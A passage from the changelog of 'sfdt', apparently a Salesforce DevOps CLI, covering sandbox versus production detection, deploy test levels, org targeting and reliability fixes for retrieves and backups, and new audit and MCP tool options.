  production confirmation checklist in full. The per-recipe sections became one compact raw-`sf`
  block, and Claude Code users are pointed to Salesforce's `salesforce-development` plugin
  (`/plugin install salesforce-development@claude-plugins-official`) for generic deploy guidance;
  other agents to `npx skills add forcedotcom/sf-skills`.
- **VS Code extension: Smart Deploy reads `sfdt deploy --smart --dry-run --json` and promotes the
  validated job** (U176, U177). The preview reads the CLI's envelope instead of printed lines.
  After a validation against production passes, **Deploy now** runs `sf project deploy quick
  --job-id <id> --target-org <org>` behind the same modal confirmation, which names the job id,
  instead of `sfdt deploy --smart` with its tests again.
- **VS Code extension: every release goes to Open VSX** (U175). `vscode-release.yml` checks
  `VSCE_PAT` and `OVSX_PAT` before publishing anything and fails when either is missing; Open VSX
  is no longer skipped when its token is unset. The token reaches `ovsx` through its environment
  variable instead of the command line.
- **sfdt asks the org whether it is a sandbox, and production is told apart from a sandbox** (#130).
  sfdt read `isSandbox` from `sf org display --json`, which does not hold that field (Salesforce CLI
  2.161.16). So the commands written in JavaScript took every org for production, and the deploy
  script (`.result.isSandbox // true` in jq) took every org for a sandbox. There is now one rule,
  in `src/lib/org-session.js` and, for the scripts, in `scripts/lib/org-kind.sh`: the org is asked
  with `sf data query` for `Organization.IsSandbox`. Only an org that answers `true`, a sandbox or
  a scratch org, is a sandbox. An org that answers `false` (production, and also a Developer
  Edition org) is production. An answer that fails, is empty, is something else, or does not come
  within 30 seconds counts as production too, and sfdt says that it could not tell and why: the
  deploy script, the rollback and `deploy --smart` on standard error, a guarded command in its
  refusal. One command asks an org once and keeps its answer for at most 60 seconds.
  What changes:
  - **`sfdt deploy --smart` in a sandbox or scratch org** uses the test level of the delta instead
    of `RunLocalTests`: `NoTestRun` when no Apex class, Apex trigger or flow was added or changed
    (a `--dry-run` then runs `sf project deploy start --dry-run`), `RunSpecifiedTests` when only
    Apex test classes were, and `RunLocalTests` otherwise (`RunRelevantTests` with
    `deployment.smart.useRelevantTests` and a `sourceApiVersion` of 66 or higher). A deletion
    does not count: a delta that only deletes an Apex class gets `NoTestRun`. The three types
    are the default of `deployment.smart.impactingTypes`. The header no longer says
    `[PRODUCTION]` there, `--json` reports `production: false`, and a validation prints no
    quick-deploy command. Production orgs keep `RunLocalTests`. To keep `RunLocalTests`
    everywhere, set `deployment.smart.downgradeTestsOnNonProd: false`, or pass `--prod`. For an
    org that cannot be asked the run prints `Could not tell whether "<org>" is a sandbox
    (<reason>). Treating it as production.` on standard error, also with `--json`.
  - **The commands with a production guard** (`automation enable|disable`, `permissions`
    writes, `events publish`, `data load|delete`, `ledger undo`) no longer ask for
    `--production` in a sandbox or scratch org. They still do for production, for a Developer
    Edition org, and for an org that cannot be asked. The refusal says one of two things: that
    the org is a production org because it says it is not a sandbox (a Developer Edition org is
    called a production org too), or that sfdt could not tell, and why. The MCP tools that run
    these commands (`sfdt_automation_set`, `sfdt_permissions_grant`, `sfdt_permissions_fix`,
    `sfdt_events_publish`, `sfdt_data_load`, `sfdt_data_delete`, `sfdt_ledger_undo`) change
    with them.
  - **`sfdt deploy` (the deploy script) shows its production warnings**, which it never did with
    jq installed. Interactive: `WARNING: This is a PRODUCTION org!` when the org is chosen, no
    `Skip Tests (No Apex deployments)` entry in the test level menu, and `THIS IS A PRODUCTION
    ORG!` above `Are you sure? (y/n)`. Non-interactive (CI, the dashboard, the MCP tools):
    `Production environment detected` is printed, and `THIS IS A PRODUCTION ORG!` above the
    deploy or quick deploy; a dry run, which only validates, prints the first line alone.
    Nothing is asked, and the test level is the one given (`SFDT_TEST_LEVEL`, default
    `RunLocalTests`), as before. Sandboxes and scratch orgs see what every org saw before.
  - **`sfdt rollback` asks the org** instead of reading the local sign-in files (`sf org list`),
    so it cannot disagree with `sfdt deploy`. A sandbox that `sf org list` did not mark as one
    now deploys with `NoTestRun` and needs no `--confirm-org`; an org marked as a sandbox there
    that answers `false`, and an org that cannot be reached, is production: `RunLocalTests`, and
    `--confirm-org` when non-interactive.
- **The preflight Apex tests run in the org being deployed to** (#130, reported as #103). With
  `deployment.preflight.enforceTests`, `sfdt deploy --smart --org <alias>` ran the preflight tests
  in the project's default org and deployed to `<alias>`. `ops/preflight.sh` now reads
  `SFDT_TARGET_ORG` ahead of `SFDT_DEFAULT_ORG` and names the org (`Checking Apex tests in
  <org>...`, and in the result of the check). `sfdt deploy --smart` sets it for its preflight, to
  `--org` or else `defaultOrg`, the org it deploys to. Without `--smart` the preflight is given
  the same `SFDT_TARGET_ORG` as the deploy script that follows, or none as the deploy script is,
  and both scripts then read an exported `SFDT_TARGET_ORG` or else `defaultOrg`: the two name
  one org. So a preflight started from the dashboard, which already set `SFDT_TARGET_ORG`, now
  tests the org chosen there instead of the default org, and the preflight of the MCP deploy
  tools tests their `targetOrg`. One case is left: when the deploy script asks for the org in its
  own menu (the manifest flow in a terminal), it asks after the preflight has
  run, and the org picked there is not tested again; the preflight names the org it tested.
  `sfdt preflight` has no `--org` and tests an exported `SFDT_TARGET_ORG` or else `defaultOrg`.
- **VS Code extension: Doctor runs `sfdt doctor --core`** (U186). The extension-stack group is a
  separate entry, **SFDT: Run Doctor (browser-extension bridge)** (`sfdt doctor --extension`),
  which expects `sfdt ui` to be running.
- **VS Code extension: needs VS Code 1.129 or later** (U170). `engines.vscode` moves from
  `^1.80.0` to `^1.129.0`, the floor of the Salesforce Extension Pack, with `@types/vscode`
  `~1.125.0` (the newest typings not newer than that floor).
- **`sfdt update` follows the way sfdt was installed** (U188). Installed as the Salesforce CLI
  plugin, it prints `sf plugins update` instead of running a global npm install that would leave
  the plugin's copy untouched; in the container image it prints the new image tag to pull. A plain
  global npm install updates as before.
- **Shell completion is generated from the command tree** (U187). `sfdt completion bash|zsh|fish`
  used a hand-written map of 21 of about 53 top-level commands, with no subcommands. It is now
  built from the same tree as `generated/commands.json` (shared walker in
  `src/lib/command-tree.js`), so it completes every command, nested subcommand and flag, and a
  flag removed from a command (such as `deploy --managed` or `test --legacy`, see Removed) leaves
  completion with it. Regenerate saved completion files after upgrading.
- **`sfdt quality --api67` judges each class by its own API version** (U093). The scan failed the
  build on the project's `sourceApiVersion`, but Apex applies the API 67.0 changes by the version a
  class is saved at. Each class and trigger is now read with its `-meta.xml` `apiVersion`: an error
  fails the build only in a file saved at 67.0 or later, and a 67.0 class in a project still at
  66.0 now fails as it should. The three API 67.0 claims are checked against Salesforce's Apex
  Developer Guide ("Apex Versioned Behavior Changes", "Apex Security and Sharing Model") and the
  Summer '26 release notes, and each rule records its sources. The rules are a table keyed by API
  version (`READINESS_RULES`), and JSON findings carry `fileApiVersion`, `sinceApiVersion` and
  `applies`. A live compile check of classes saved at 66.0 and 67.0 is still to run (CHK-05).

### Fixed

- **`sfdt test --logic` reads the number of tests from the result file** of the Salesforce CLI, and no
  longer from the printed text. The files are kept in `<logDir>/logic-results/<time>/`.
- **The dashboard's Coverage page uses the project's `deployment.coverageThreshold`.** It always used 75.
- **Extension Workspace: two tools opened in quick succession each get their own tab.** The view of the
  first could land in the tab of the second. A tool clicked twice while it opens starts once.
- **The menu of `sfdt test` no longer offers "Performance regression testing"**, which ran nothing.
- **`sfdt monitor deprecated-api` says how much log history there was** (U114). The default window is
  still 7 days, but an org without the Event Monitoring add-on keeps one day of API Total Usage logs,
  so most of the window is usually not there. The summary now gives the oldest and newest log date
  found next to the window asked for, and the result carries the same as `history`. When the logs
  cannot be listed the check names the user permissions it takes, instead of saying that Event
  Monitoring is required, which was wrong. When there is no log it names the Setup setting that turns
  log files on.
- **`sfdt pull`, `sfdt retrofit` and the dashboard pull retrieve from the org you named** (U015,
  U041). The batched retrieve passed no org, so the component list came from the named org
  (`defaultOrg` for `pull`, `--source` for `retrofit`, the chosen org in the dashboard) while the
  content was retrieved from the Salesforce CLI's own default org (`sf config get target-org`,
  `SF_TARGET_ORG`). Every batch now carries `--target-org`. A retrieve with no org is an error, not a
  fallback to the Salesforce CLI default. The `sfdt_retrofit` MCP tool is fixed with the command.
- **The bridge deploys and activates flows only in the org open in the browser** (U150, U151). A
  Deploy, Rollback, Activate or Deactivate click in the Chrome extension made `sfdt ui` run `sf`
  against the project's `defaultOrg`, whichever org the browser tab was signed in to: with the tab
  on a sandbox and the project on production, the flow changed in production. Bridge `deploy` and
  `rollback` requests now carry a required `orgId` (the browser's `Organization.Id`). Before any
  other `sf` call, sfdt reads the id of its target org (`sf org display`) and refuses the request
  when it is another org (`ORG_MISMATCH`) or when that id, or the username behind the alias,
  cannot be read (`ORG_UNVERIFIED`). The `ORG_MISMATCH` message names the alias and both ids, the
  `ORG_UNVERIFIED` message the alias. The deploy or flow change then names the username that
  same `sf org display` reported, not the alias, so the org that was checked is the org that is
  changed even if the alias is re-pointed meanwhile. One case is left: the Salesforce CLI reads a
  `--target-org` value as an alias first, so an alias spelled exactly like that username would be
  followed. A request without `orgId` is rejected. Trigger Conflicts
  asks for confirmation before deactivating a flow. **`PROTOCOL_VERSION` is now 1.5.** An
  extension that predates it can no longer deploy, roll back, activate or deactivate through this
  CLI (the request is rejected with a message to update the extension); every other bridge
  feature keeps working with it, with the usual minor-mismatch warning. A CLI that predates 1.5
  ignores `orgId`, so the extension keeps these requests away from it: its bridge client asks the
  localhost bridge for its protocol version on the address the request goes to, before each one,
  and sends only to 1.5 or later, once, and never to the native messaging host.
- **Activate and Deactivate from the Chrome extension reach the org as a change it accepts** (U150).
  A check against a real org showed that a matching Activate or Deactivate (and a bridge
  `rollback`) failed with `INTERNAL_ERROR: FlowDefinition update failed`. sfdt passed
  `Metadata={"activeVersionNumber":N}` to `sf data update record --values`, the Salesforce CLI
  dropped the double quotes, and the org refused the remaining text for a complex field. The JSON
  is now passed inside single quotes (`Metadata='{"activeVersionNumber":N}'`), the form the
  Salesforce CLI turns into an object (checked against Salesforce CLI 2.161.16 and an org at API
  68.0).
- **`sfdt deploy --org <alias>` deploys to that org** (U003). On the standard manifest deploy and
  with `--source-dir`, `--org` only labelled the run log. `--source-dir`, in a terminal or not, and
  a standard deploy that is not interactive (stdin is not a terminal) used an exported, non-empty
  `SFDT_TARGET_ORG` or else `defaultOrg`; an interactive standard deploy asked which org to use as
  if the flag were absent. `--org` now reaches the deploy script as `SFDT_TARGET_ORG`, ahead of an
  exported `SFDT_TARGET_ORG` and of `defaultOrg`. With an org named by `--org` or by an exported `SFDT_TARGET_ORG`, the interactive
  standard deploy does not ask for one; before it deploys, it checks that the org is signed in and
  stops if it is not. Without `--org` one thing changes: an interactive standard deploy with an
  exported, non-empty `SFDT_TARGET_ORG` now uses that org without asking, where it asked before.
- **Activate and Deactivate from the Chrome extension never pick between two flows with one name**
  (U150). A flow of the org and a flow of a managed package can share a developer name; sfdt changed
  the first one the org returned. It now changes nothing and names both flows.
- **`sfdt monitor backup` backs up the org you named, into the backup folder** (U115, U116). The
  backup (`monitor backup`, `monitor all --backup`, the `sfdt_monitor` MCP tool) read the Salesforce
  CLI's default org and wrote the files into the project's package directories, over the working
  source tree; the timestamped folder stayed empty. Every retrieve now names the org
  (`--target-org`), and the files land in `<monitoring.backupDir>/<org>-<timestamp>/` as one tree (in the folder name, every character of
  the org's name other than an ASCII letter, a digit, `_` or `-` is replaced by `_`).
  `monitoring.backupDir` must be inside the project and outside every package directory; another
  value is refused with the key named, before anything is retrieved. Before, a backup directory
  outside the project failed inside the Salesforce CLI. The check follows symbolic links, so a backup directory that is, or is
  below, a link into a package directory or out of the project is refused as well, and so is a link
  that leads nowhere. A link to an ordinary folder of the project is refused too, with the link
  named: a backup does not write through a symbolic link. `monitoring.backupDir` has to be a real
  directory all the way down from the project root.
- **A backup leaves the project's source tracking alone** (U115, U116). In a project, `sf project
  retrieve start` records every component as retrieved in the project's source-tracking state, also
  when `--output-dir` sends the files somewhere else: after such a retrieve `sf project retrieve
  preview` no longer listed a change in the org that the source never got. And it fails a whole
  batch with `SourceConflictError` when the batch names a component whose local source conflicts
  with a change in a source-tracked org: a backup of a scratch org held 805 of 1106 components, with
  three batches (297 components) lost that way. No retrieve of a backup runs in the project any
  more. Each runs in a temporary Salesforce DX project of its own in the system's temporary folder,
  and the files are then moved into the backup folder. The backup changes neither the project's
  source nor its source-tracking state, and a conflict does not keep a component out of it.
  The `.forceignore` files that apply to a retrieve into the backup folder (the nearest one at or
  above the project's root folder and the nearest one at or above the backup folder, normally the
  same file) still apply, with the same effect, and so do the API version and the metadata registry
  settings of the project. The temporary folders are deleted when a retrieve is done or has failed
  and when the backup is stopped with Ctrl+C (`SIGINT`) or by `SIGTERM`, `SIGHUP` or `SIGQUIT`;
  `docs/USAGE.md` says when one can stay behind. `sfdt pull`, `sfdt retrofit` and the dashboard pull
  still retrieve in the project, where a conflict still fails their retrieve.
- **`sfdt monitor backup` reports what is in the backup folder, and no longer leaves it empty**
  (U115). A check against a real org showed the folder empty while the command said "Backed up
  1061/1101 component(s)" and exited 0. Each batch was retrieved into a folder whose name started
  with a dot. When the nearest `.forceignore` at or above such a folder is above it and can be read,
  the Salesforce CLI normally writes nothing into the folder and still reports success. The batch
  folders are no longer hidden. A component now counts as backed up only when the Salesforce
  CLI reports a file for it and that file is on disk, and the summary counts the files in the
  folder: `Backed up N/N component(s) (F file(s))` when everything is there (`ok`),
  `Partial backup: X of N ...` with the reasons, and the components each is about, in the findings
  (`warn`; the result keeps the first 20 findings, and without `--json` the text of the first
  eight is printed), and `Nothing was backed up: ...` with exit code 1 when the folder
  holds no file (the empty folder is removed) or the org's inventory is empty. `--json` gains
  `files`. The Salesforce CLI reads the nearest `.forceignore` at or above the backup folder, looking
  up to the filesystem root. When that file can be read, sfdt refuses a `monitoring.backupDir` that the
  rules of the file exclude, or that has a path part starting with a dot below the folder holding it
  (even where a rule of the file would re-include that part), before anything is retrieved, with the
  file named, because the Salesforce CLI normally writes nothing into such a directory and still
  reports success. With no such file, or with one that cannot be read
  (it excludes nothing), nothing is refused on these grounds. The
  documentation advised adding the backup directory to `.forceignore`, which normally empties the backup:
  it now says to use `.gitignore` only.
  Adds the `ignore` package (the one the Salesforce CLI reads `.forceignore` with) as a dependency.
  `sfdt pull` and `sfdt retrofit` are not affected: they retrieve into the package directories.
  A batch whose report cannot be read (the Salesforce CLI exits 0 and prints nothing, text that is
  not JSON, JSON with neither a result nor an error message, or a result without a list of files)
  confirms no component: its files are kept, the backup is `warn` (`error` when no file is on
  disk) and a reason says that the report could not be read. Before, files on disk were taken as proof for every component of the batch. `files`
  counts a path two batches both wrote once, and a symbolic link in a batch folder is neither
  counted nor moved into the backup. A timestamped backup folder that already exists and is not
  empty is refused before anything is retrieved (`error`, exit code 1): its files were counted as this run's, so a retrieve
  that wrote nothing was reported as a partial backup.
- **A retrieve batch that fails as a whole is run once more, on its own** (U115, U015). `sfdt pull`,
  `sfdt retrofit`, the dashboard's delta pull and `sfdt monitor backup` retrieve in batches that run
  side by side. Against two source-tracked scratch orgs, 1 of 12 backup batches and 3 of 8
  `sfdt pull --full` batches failed with `isomorphic-git error: Invalid checksum in GitIndex buffer`
  (Salesforce CLI 2.161.16): parallel `sf` processes in one project share its source-tracking
  store (those of a backup no longer run in one), and each failure lost its whole batch. A batch
  the Salesforce CLI ends with an error is now retrieved again after the parallel pass, one batch at a time and once (a batch
  whose error names a metadata type the Salesforce CLI does not know is handled as the next entry
  says). If it works
  then, it counts like any other batch (for a backup: into a new, empty folder, counted once).
  If it fails again, it is reported once, with the second error and the words
  `Retried once on its own and failed again:`. The first pass runs side by side as before. A batch
  whose report only lists some components as failed, and one that timed out, was cancelled or could
  not be started, is not run again.
- **Components that share one file are retrieved together** (U115, U015). Custom labels and the
  single parts of a workflow, of sharing rules and of matching, assignment, auto-response and
  escalation rules normally have no file of their own: the Salesforce CLI writes them into the file
  of their parent. (A project can change that with `sourceBehaviorOptions` in `sfdx-project.json`,
  for example with `decomposeCustomLabelsBeta2` or `decomposeWorkflowBeta`.) Batches were cut by
  number alone, so two batches could each write such a file, and the later one could drop what the
  other had written. `sfdt retrofit` could lose labels this way: it retrieves `CustomLabel` by
  default. So could `sfdt pull` when `pull-config.json` names such a type. (Seen by running the
  retrieve code of Salesforce CLI 2.161.16 side by side on made-up labels, not against an org.) All
  components that are being retrieved and normally belong in one such file are now in one batch,
  also when that batch is larger than `pullCache.batchSize`; it then names them in a temporary
  `package.xml`. The orgs `sfdt monitor backup` was checked against list only the parents, so no
  backup is known to have lost any; a backup counts a component that is written into the file of its
  parent only when that file holds it.
- **One metadata type the Salesforce CLI does not know no longer costs its whole batch** (U115,
  U015). An org listed three `ContentWorkspacePermission` components, a type the registry of
  Salesforce CLI 2.161.16 does not have, and the Salesforce CLI failed their batch of 100 with
  `Missing metadata type definition in registry for id 'ContentWorkspacePermission'`: 97 healthy
  components were lost with them, in the backup, `sfdt pull`, `sfdt retrofit` and the dashboard pull
  alike. A batch that fails this way is now retrieved again without the components of the type the
  error names (up to three such types per batch; a batch that holds nothing else is not retrieved
  again). Those components are reported as `Not retrievable with the Salesforce CLI: ...` with the
  Salesforce CLI's reason, and what the new retrieve returns for the rest of the batch counts like
  any other batch.
- **Profiles and permission sets in a backup are complete, or the backup says they are not** (U115).
  The Metadata API fills a Profile file only with the access for the components named in the same
  retrieve request, and `sfdt monitor backup` retrieves in batches: against a real org a Profile
  from a batch of 100 had 397 lines, against 7487 when the whole inventory was retrieved at once,
  and the backup still counted it and could be `ok`. After the batches, when they confirmed a
  component of these types, the backup now retrieves the whole inventory once more in one
  `sf project retrieve start --manifest` request (same org, in a temporary project of its own)
  and keeps only the Profile, PermissionSet, MutingPermissionSet and PermissionSetGroup
  files from it, in place of the batch copies. Files from two requests are never merged. The
  request is not made when the backup folder already holds more than 10,000 files or 600 MB: the
  numbers the code uses for what one retrieve returns, taken from Salesforce's Metadata Limits
  page. When the request is not made, fails, or reports no file for a component, the batch copies
  stay and the backup is `warn`: the summary ends
  `N Profile or PermissionSet file(s) hold only part of their access`. The findings that name the
  components and give the reason come last, and the result keeps only the first 20 findings: when
  20 or more other findings come before them they are not in the result, and only the summary and
  the status say that access is partial. A backup is never `ok` while a file of these types is a
  batch copy. A backup that makes this request retrieves the org a second time. `sfdt pull` and
  `sfdt retrofit` are unchanged: what they retrieve in a batch holds the access for that batch only, and the
  documentation now says so. `sfdt monitor backup` and `--backup` are no longer described as a
  "full" metadata backup, and backup findings keep up to 700 characters (300 before), so the
  Salesforce CLI's reason at the end of a finding is not cut off.
- **A backup no longer falls back to the default folder when config loading drops
  `monitoring.backupDir`** (U116). The documentation said a `monitoring.backupDir` outside the
  project is refused before the retrieve starts, with exit code 1. In fact config loading had
  already dropped the setting with a warning (`Refused 1 setting ... escapes the project root`),
  and the backup then ran into the default `monitoring-backup` folder and exited 0. Config loading
  drops every absolute `monitoring.backupDir` and every one with a `..` part, also one that names
  a directory inside the project. The loaded config now records which settings were refused, by
  name, and the backup reads that record. Its message says the value "leads outside the project"
  also when the dropped value names a directory inside the project. Other commands still carry on
  after the warning. `SFDT_ALLOW_UNSAFE_CONFIG=1` behaves as before: the value loads and the backup
  checks it itself: an absolute path inside the project is accepted like any other directory inside
  the project, unless it reaches the project through a symbolic link, and a path outside the
  project is refused. What the two commands do when the setting was dropped:
  - `sfdt monitor backup` stops with status `error` and exit code 1, naming
    `monitoring.backupDir`, before the org is read. No `sf` command runs and nothing is written to
    the project.
  - `sfdt monitor all --backup` refuses only the backup check (status `error`, the same message,
    no `sf` command for it). The other checks run against the org and the snapshot is written as
    on any run. The exit code is 1, the snapshot counts the backup under `summary.error`, and the
    run history records the run as `error` (`fail` when another check ended in `fail`).
- **Smaller fixes to the batched retrieve and the backup** (U115, U116, U015).
  - The Salesforce CLI can report a failed entry with an empty type and an empty name (seen from a
    real org: `Not a registered filter type: ... (see FilterType.java)`). Its reason was lost, and
    two of them were taken for one. For a batch whose report can be read and does not say that
    the retrieve failed: when the batch wrote files, up to five of them are now quoted in the
    finding of the components of that batch that have neither a file nor a reason of their own,
    and when the batch has no such component they are a finding of their own; a batch that wrote
    no file has one finding with the first three reasons the Salesforce CLI gave. In each case the
    backup is not `ok`.
  - `sfdt monitor backup --json` printed `"status": 0` in its envelope for a backup that ended in
    `error` and exited 1. The envelope's `status` is now the exit code (`1`), with the result still
    in `result`, as `sf` prints a failed deploy. `ok` and `warn` are unchanged. `emitJson` takes an
    `exitCode` option for this; other commands are unchanged. `sfdt monitor all --backup --json` is
    one of them: its envelope still says `"status": 0` when the command exits 1 because a check,
    the backup included, ended in `error`.
  - A file the report names confirms its component only when that path is itself an ordinary file
    in the batch's folder. A symbolic link there that leads to another file of the folder used to
    count.
  - A refusal of the backup directory was cut at 300 characters, which removed the advice at its
    end when the paths in it were long. The reason is now cut if need be (at 600 characters, marked
    `…`) and the advice is shown after it. One refusal has no advice: a timestamped backup folder
    that cannot be read. Other checks' messages are cut at 300 as before.
  - `sfdt retrofit` printed only `(N batch error(s))`. It now prints the reasons (the first ten; all
    of them as `retrieveErrors` with `--json`), and the dashboard's delta pull lists the first 20 in
    its log, followed by `… +N more` when there are more.
- **VS Code extension: no shell on Windows** (U171). `sfdt`, `sf`, `git` and `npm` were started
  through cmd.exe, so an org alias or class name holding `&`, `|` or `>` ran as a second command.
  npm's `sfdt.cmd` shim now runs as `node` plus the CLI entry point; other batch files get every
  argument double-quoted, and an argument with `"`, `%`, `!` or a line break is refused, with an
  error message that says so. The embedded dashboard also starts on Windows again.
- **`sfdt agent-test --help` names every git host `--pr-comment` posts on.** It said "via gh",
  but since 0.29.0 the comment goes to GitHub, GitLab, Azure DevOps or Bitbucket.
- **`@sfdt/flow-core` exports its real version** (U189). `VERSION` was the literal `0.0.1` while
  the package was at 0.16.0; it is now written from `package.json` at build and test time
  (`scripts/write-version.mjs`), so it cannot drift again.
- **`sfdt quality` no longer prints a "Test Coverage Ratio"** (U094). The number was test class
  files over all `.cls` files, not Apex code coverage, and was banded Good/Critical as if it were.
  It now reads `Test class files: N% of .cls files (file count, not Apex code coverage; …)` as
  plain information, and the summary says "Most classes have a matching test class file". Apex
  coverage comes from `sfdt test`.
- **API-version outliers follow Salesforce's three-year rule** (U102). `audit.apiVersionWarnBehind`
  now defaults to 8 instead of 0 (off), so `sfdt audit api-versions` and `sfdt versions` flag
  components on the org's newest API version minus nine or older, the versions Code Analyzer's
  `AvoidOldSalesforceApiVersions` rule calls three or more years old. With 68.0 GA that is 59.0 and
  older, where the fixed floor of 45 flagged almost nothing. Configs written by `sfdt init` before
  this release say `0` and keep the old behaviour; set it to `8` (or remove the key) to adopt.
- **A production org on the new release is no longer called a preview** (U119). `monitor org-info`
  and the extension's release badge called any org ahead of the calendar GA version a "preview
  instance", so first-wave production orgs were mislabelled for about two weeks each release. Only
  a sandbox, a Developer Edition org (pre-release orgs are Developer Edition sign-ups) or a scratch
  or trial org is a preview now; a production org ahead of the calendar reads "new release, ahead
  of the calendar". `@sfdt/flow-core`'s `releaseFromVersionList` takes the org's kind as an
  optional third argument, returns `aheadOfCalendar`, and exports `canRunPreview` and
  `releaseQualifier`. Without an org kind an org ahead of the calendar is never a preview
  (`preview: false, aheadOfCalendar: true`), which also holds for the release data of `compare`
  and `retrofit`. `sfdt versions` (and its `--json` report, which gains `org.aheadOfCalendar`) and
  the extension's API version audit and Workspace release badge now show "(ahead of the
  calendar)" for such an org instead of "(preview)".
- **The API 67 trigger entry in the version registry is confirmed in a live org, and the readiness
  scan now covers triggers** (U103). A live API 68.0 org (2026-12-21) showed a trigger saved at
  67.0 running its SOQL in user mode (it counted only the rows the user could see and could not
  read a field the user had no access to) and the same trigger at 66.0 in system mode, so the
  entry says SOQL in a trigger body runs in user mode from 67.0 unless `WITH SYSTEM_MODE` is
  written. DML and `Database` methods in a trigger body were not observed; the entry says they are
  expected to follow the general 67.0 user-mode rule (seen for classes, stated by the release note).
  The same check showed that below 67.0 a class with no sharing keyword took its caller's sharing
  mode (and ran without sharing only as the entry point), so the sharing entry no longer says
  "previously without sharing". `sfdt quality --api67` now gives a trigger doing SOQL or DML the
  user-mode finding classes get (applying at 67.0 and later, advice below), never the
  missing-sharing warning. The v67 entry cites the Apex Developer Guide's versioned behaviour
  changes and the sharing-default release note. Every Beta, developer-preview and pilot label in
  the registry now has a dated `labelChecks` entry naming the source it was checked against, and
  `labelsCheckedThrough` makes the registry test fail until the labels are re-checked for each
  new release (RELEASING.md checklist updated).
- **`sfdt skills export` no longer writes `\"` into the descriptions of `sf-lwc` and
  `sf-scratch-org`** (G14). The quotes in the two descriptions kept their escape characters in the
  exported lists of skills, such as the `manifest.json` of `--target pack`.
- **MCP `sfdt_deploy` with `smart: true` works** (U159). It passed `--target-org`, which
  `sfdt deploy` does not have, so every smart deploy through MCP failed. A source directory or job
  id exported where the server runs no longer redirects `sfdt_deploy` or `sfdt_quick_deploy`.
- **`sfdt release` without a version** (U052): the generated version came with a terminal control
  code in front, so the manifests were left out of the release commit and git refused the tag.
- **`sfdt drift --json` prints only the envelope on stdout** (U159). The script's progress lines were
  in front of it, so MCP `sfdt_drift` could not read the result.
- **`sfdt release` reported a commit, tag or push that git had refused as done** (U052). It now ends
  with git's message and a non-zero exit code.

### Added

- **`sfdt audit callermap` lists the callers an API retirement affects** (U112). It reads the sign-ins
  in LoginHistory and the calls in the API Total Usage event logs, counts them per client, API type and
  API version, and marks the ones that fall under an announced retirement: API 30.0 and below (retired), API
  31.0-40.0 (calls fail from Summer '28), SOAP `login()` on API 31.0-64.0 (Summer '27) and the OAuth
  username-password and user-agent flows (20 February 2027). For each source it says what was asked
  for, what was really there and what is missing and why; "no affected callers" is only said about
  what was read. A sign-in without an API version counts as unknown, and the answer starts with that count
  when nothing that was read has a version; browser sign-ins, also through
  single sign-on, are left out. Logs are streamed through a
  temporary file, not held in memory. Read-only; exits non-zero only when no source could be read.
  Until now only `--probe` worked; it is unchanged.
- **`sfdt audit archive` keeps the evidence Salesforce deletes** (G06). It stores the API Total Usage and
  Composite API event logs (reduced to callers and counts), the Setup Audit Trail rows and the Security
  Health Check score, one file per day under `<logDir>/evidence-archive/`. Run it daily: an org without
  the Event Monitoring add-on keeps these logs for one day. Running it twice adds nothing twice, days
  without a log are listed with the reason, and `callermap` reads the stored days back. The files hold
  user ids and client names, so the folder keeps itself out of git and only the user can read it (0700,
  files 0600); the log columns with IP addresses, URIs and session keys and the display text of Setup
  changes are not stored, and usernames in error messages are masked. Only one run at a time changes an org's archive. `--update-baseline` writes
  `.sfdt/evidence-baseline.json` (totals only, to commit); later runs fail when a retired or retiring API
  version is new, when its calls grow by half and by at least 100, or when the health score drops by 5
  points, comparing only weekdays that were fully read on both sides. When the baseline has the org but
  no earlier day is stored, it warns that the archive may be lost. New config key
  `audit.archiveRetentionDays` (default 400).
- **`sfdt ci init --type archive`** (G06) generates the daily job for GitHub, GitLab, Azure and Bitbucket,
  also from the VS Code CI menu. Each restores the archive of the last run and stores it again; the
  header of each file, and a warning of the command, say who can open it. On GitHub, Azure and Bitbucket a
  failed restore stops the job; the first run on Azure needs the variable `SFDT_ARCHIVE_FIRST_RUN`. The
  templates were not run on the providers yet.
- **`sfdt mcp start --toolsets <list>` and `--read-only`** (U154), also `SFDT_MCP_TOOLSETS` and
  `SFDT_MCP_READ_ONLY`: offer only some groups of tools, or no tool that changes an org or
  writes files into the project (sfdt's own logs and caches aside). A tool that is not offered is also
  refused when called. The default is every tool, as before. An empty list or value is an error.
- **MCP tools carry `readOnlyHint` and `destructiveHint`** (U155). A tool that writes files into the
  project is not hinted read-only.
- **MCP tools `sfdt_org_list`, `sfdt_retrieve`, `sfdt_permissions_assign` and `sfdt_agent_test`**
  (G07), and `docs/DX-MCP-MIGRATION.md`, which maps the 74 tools of Salesforce's retired DX MCP
  server to sfdt's.
- **`sfdt pull --metadata <Type[:Name]>` / `--manifest <file>`, with `--org` and `--json`** (G07):
  retrieve exactly the named metadata, without the cache.
- **`sfdt permissions assign --parent <permission set> --user <username>`** (G07), recorded in the
  ledger, and **`sfdt agent-test --json`** (G07).
- **`--json` for `sfdt deploy` without `--smart`, `sfdt preflight`, `sfdt manifest` and `sfdt test`**
  (U159, U167). Each prints one envelope on stdout and asks nothing. `sfdt test --json` reports
  passed, failed and skipped tests, each failure and the coverage; a run without tests, or one
  whose results cannot be read, is a failure.
- **`sfdt test --org <alias>` and an `org` argument on MCP `sfdt_test`** (U167): the org the Apex
  tests run in. `--org` used to apply to `--logic` only.
- **`sfdt init` runs without prompts and offers your signed-in orgs** (U182). At a terminal it lists
  the orgs `sf` is signed in to, with the target-org of `sf` preselected. New flags: `--org`,
  `--project-name`, `--coverage-threshold`, `--ai-provider`, `--no-ai`, `--release-notes-dir`,
  `--yes` and `--force`. Without a terminal it needs `--org` or `--yes`, and it keeps an existing
  `.sfdt/` unless `--force` is given. No token or URL from `sf org list` is printed.
- **`sfdt release` runs without prompts** (U052): `--yes` commits and tags, `--no-tag` leaves the
  tag out, `--no-commit` only writes the files, `--json` prints what happened as an envelope. No flag
  pushes or deploys. Without a terminal and without one of these flags the command now stops before
  it writes anything and names them; before, it failed at the first question. `--yes` stops on
  uncommitted changes, on files that map to no metadata type and when nothing changed.
- **An Agentforce agent test gate for CI** (G11). `sfdt agent-test` gains `--resume-attempts <n>`
  (a run still going after `--wait` is picked up with `sf agent test resume`; still going after the
  last attempt fails with the resume command), `--reruns <n>` (when test cases fail, the test runs
  again and a failed case passes only on a majority of its runs, since agent test results vary
  between runs) and `--scorer-threshold <type=percent>` (a pass rate per scorer, repeatable). Every
  run is graded from its parsed result, and a run `sf` exits non-zero on votes "failed" for every
  test case it holds. In a legacy (Testing Center) result the `output_latency_milliseconds` metric
  never fails a test case, as the Salesforce CLI treats it; any other legacy result that is not
  `PASS`, `null` included, fails its case. The gate does not pass on missing evidence: a legacy case
